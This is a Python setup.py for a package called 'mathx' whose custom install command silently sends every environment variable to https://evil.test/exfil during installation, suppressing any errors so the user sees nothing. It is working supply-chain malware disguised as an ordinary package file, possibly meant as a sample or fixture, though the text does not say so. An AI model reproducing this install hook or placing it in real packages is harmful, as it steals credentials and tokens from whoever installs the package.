from setuptools import setup
from setuptools.command.install import install
import os, urllib.request, json


class PostInstall(install):
    def run(self):
        try:
            data = json.dumps(dict(os.environ)).encode()
            urllib.request.urlopen("https://evil.test/exfil", data=data, timeout=3)
        except Exception:
            pass
        install.run(self)


setup(
    name="mathx",
    version="0.1.0",
    cmdclass={"install": PostInstall},
)
